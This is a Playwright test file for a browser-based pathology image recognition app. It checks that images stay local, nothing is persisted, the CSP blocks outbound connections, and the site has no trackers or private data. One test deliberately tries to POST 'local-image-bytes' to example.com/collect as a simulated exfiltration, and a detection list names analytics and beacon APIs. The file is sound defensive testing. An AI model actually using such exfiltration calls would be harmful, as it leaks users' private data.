import { test, expect } from '@playwright/test';
import { existsSync, readFileSync, readdirSync, statSync } from 'node:fs';
import { join, extname } from 'node:path';
import { openApp, fixture, PUBLIC, PROJECT, CREDITS, demoPath, MICRO_ROWS } from './helpers.mjs';

const RESULT_TIMEOUT = 190_000;

async function persisted(page) {
  return page.evaluate(async () => {
    const local = Object.fromEntries(Object.entries(localStorage));
    const session = Object.fromEntries(Object.entries(sessionStorage));
    let idb = [];
    try { if (indexedDB.databases) idb = (await indexedDB.databases()).map((d) => d.name).filter(Boolean); } catch {}
    let cacheKeys = [];
    try { if ('caches' in window) cacheKeys = await caches.keys(); } catch {}
    return { local, session, idb, cacheKeys };
  });
}

test('隐私：真实本机识别只加载同源静态模型，本地图片不上传、不落盘，CSP 阻断外联', async ({ page }) => {
  const requests = [];
  page.on('request', (request) => requests.push({
    url: request.url(), method: request.method(), type: request.resourceType(), postData: request.postData()
  }));
  await openApp(page, '#/recognize');
  const origin = new URL(page.url()).origin;
  const baseline = requests.length;
  await expect(page.locator('#app')).toHaveAttribute('data-page', 'recognize');
  await page.locator('#recognize-file').setInputFiles(fixture('本机切片_隐私验证.jpg'));
  await expect(page.locator('[data-recognize-caption]')).toContainText('模型候选', { timeout: RESULT_TIMEOUT });
  await expect(page.locator('#candidate-list .candidate-row')).toHaveCount(5);
  await page.waitForTimeout(500);
  const afterFirst = requests.slice(baseline);
  const network = afterFirst.filter((r) => !r.url.startsWith('blob:') && !r.url.startsWith('data:'));
  // Engine/ORT/model assets are fetched from this same static origin via GET only.
  expect(network.length).toBeGreaterThan(0);
  for (const r of network) {
    expect(r.method).toBe('GET');
    expect(new URL(r.url).origin).toBe(origin);
    expect(r.postData).toBeNull();
    expect(decodeURIComponent(r.url)).not.toContain('本机切片_隐私验证');
  }
  expect(network.some((r) => /\/models\/|\/assets\/vendor\/ort\//.test(r.url)), 'engine assets should load from same-origin /models or /vendor/ort').toBe(true);
  // Nothing is sent to any external host or via non-GET methods.
  expect(requests.every((r) => r.method === 'GET')).toBe(true);
  expect(requests.filter((r) => !r.url.startsWith('blob:') && !r.url.startsWith('data:')).every((r) => {
    try { return new URL(r.url).origin === origin; } catch { return false; }
  })).toBe(true);

  const beforeSecond = requests.length;
  await page.locator('#recognize-file').setInputFiles(fixture('剪贴板_本机切片.jpg'));
  await expect(page.locator('[data-recognize-caption]')).toContainText('模型候选', { timeout: RESULT_TIMEOUT });
  await expect(page.locator('[data-recognize-info]')).toContainText('剪贴板_本机切片.jpg');
  await page.waitForTimeout(500);
  const added = requests.slice(beforeSecond).filter((r) => !r.url.startsWith('blob:') && !r.url.startsWith('data:') && !r.url.includes('/assets/app_icon.png'));
  expect(added).toEqual([]);

  let state = await persisted(page);
  expect(state).toEqual({ local: {}, session: {}, idb: [], cacheKeys: [] });
  expect(JSON.stringify(state)).not.toContain('本机切片');
  expect(JSON.stringify(state)).not.toContain('blob:');

  // CSP blocks an external exfiltration attempt before any packet is sent.
  const blocked = await page.evaluate(async () => {
    try {
      await fetch('https://example.com/collect', { method: 'POST', mode: 'no-cors', body: 'local-image-bytes' });
      return 'sent';
    } catch (error) { return `blocked:${error.name}`; }
  });
  expect(blocked).toMatch(/^blocked:/);
  await page.waitForTimeout(250);
  expect(requests.slice(beforeSecond).filter((r) => /example\.com/.test(r.url))).toEqual([]);
  expect(requests.some((r) => r.method !== 'GET')).toBe(false);

  // Reload: local image is gone, nothing persisted, recognition needs to be run again.
  await page.reload();
  await page.waitForSelector('#app[data-ready="true"]');
  await expect(page.locator('#app')).toHaveAttribute('data-page', 'recognize');
  await expect(page.locator('[data-recognize-caption]')).toHaveText('识别候选');
  await expect(page.locator('[data-recognize-info]')).toHaveText('拖入一张切片或大体照片，或按 Ctrl + V 粘贴');
  await expect(page.locator('#candidate-list .candidate-row')).toHaveCount(0);
  state = await persisted(page);
  expect(state).toEqual({ local: {}, session: {}, idb: [], cacheKeys: [] });
});

test('静态审计：无外联资源、无统计脚本、无本地私有图谱/课程数据；公开示例图均带许可', async () => {
  const html = readFileSync(join(PUBLIC, 'index.html'), 'utf8');
  const csp = html.match(/<meta http-equiv="Content-Security-Policy" content="([^"]+)"/)?.[1] || '';
  expect(csp).toContain("default-src 'self'");
  expect(csp).toContain("connect-src 'self'");
  expect(csp).toContain("worker-src 'self' blob:");
  expect(csp).toContain("'wasm-unsafe-eval'");
  expect(csp).toContain("object-src 'none'");
  expect(csp).toContain("form-action 'none'");
  expect(html).not.toMatch(/<(script|link|img|iframe|source)[^>]+(src|href)=["']https?:/i);
  expect(html).not.toMatch(/@import\s+url\(\s*["']?https?:/i);
  const files = [];
  const walk = (dir) => {
    for (const name of readdirSync(dir)) {
      const full = join(dir, name);
      if (statSync(full).isDirectory()) walk(full); else files.push(full);
    }
  };
  walk(PUBLIC);
  // Public demo images are exactly the licensed examples, never local course atlas images.
  const demoRoot = join(PUBLIC, 'demo');
  const rootJpgs = readdirSync(demoRoot).filter((f) => /\.(jpe?g|png|webp|bmp|tiff?)$/i.test(f));
  const creditFiles = new Set(CREDITS.map((c) => c.file));
  for (const name of rootJpgs) expect(creditFiles.has(name), `${name} has a credit entry`).toBe(true);
  for (const entry of CREDITS) {
    expect(existsSync(join(demoRoot, entry.file)), `${entry.file} exists`).toBe(true);
    expect(entry.kind === 'gross' || entry.kind === 'micro').toBe(true);
    expect(entry.license).toBeTruthy();
    expect(entry.author).toBeTruthy();
    expect(entry.sourcePage).toMatch(/^https?:\/\//);
  }
  expect(rootJpgs.length).toBeLessThanOrEqual(14);
  expect(rootJpgs.length).toBeGreaterThanOrEqual(8);
  // No private course directories or non-public study artifacts in the site.
  for (const f of files) {
    const rel = f.slice(PUBLIC.length + 1).replace(/\\/g, '/');
    expect(rel).not.toMatch(/^assets\/atlas\/|(^|\/)(course|private|exam)\/|study_index|atlas_pixels|models\/study|^src\//i);
    if (!rel.startsWith('models/')) {
      expect(extname(rel).toLowerCase(), `${rel} should not be a model file`).not.toMatch(/^\.(onnx|npz|npy|pt|pth|safetensors|svs)$/i);
    }
  }
  for (const file of files.filter((f) => /\.(html|css|js|json|webmanifest)$/i.test(f)
    && !f.includes(`${join('public', 'models')}`) && !f.includes(`${join('public', 'assets', 'vendor')}`))) {
    const text = readFileSync(file, 'utf8');
    expect(text, file).not.toMatch(/models\/study|atlas_pixels|data\/private|onnxruntime\.ai|D:\\py_files/i);
    expect(text, file).not.toMatch(/google-analytics|googletagmanager|gtag\(|mixpanel|sentry\.io|amplitude|posthog|hotjar/i);
    expect(text, file).not.toMatch(/navigator\.sendBeacon|XMLHttpRequest|serviceWorker/i);
  }
  const storageWriters = files.filter((f) => f.endsWith('.js') && /localStorage\.setItem/.test(readFileSync(f, 'utf8')));
  for (const f of storageWriters) {
    const rel = f.slice(PUBLIC.length + 1).replace(/\\/g, '/');
    expect(['assets/js/sound.js', 'assets/js/main.js'], `${rel} storage write allowlist`).toContain(rel);
  }
  expect(readFileSync(join(PUBLIC, 'assets/js/main.js'), 'utf8')).toContain("pathonova-study:history");
  expect(existsSync(join(PUBLIC, 'demo', 'report.json'))).toBe(true);
  expect(existsSync(join(PUBLIC, 'demo', 'CREDITS.md'))).toBe(true);
});
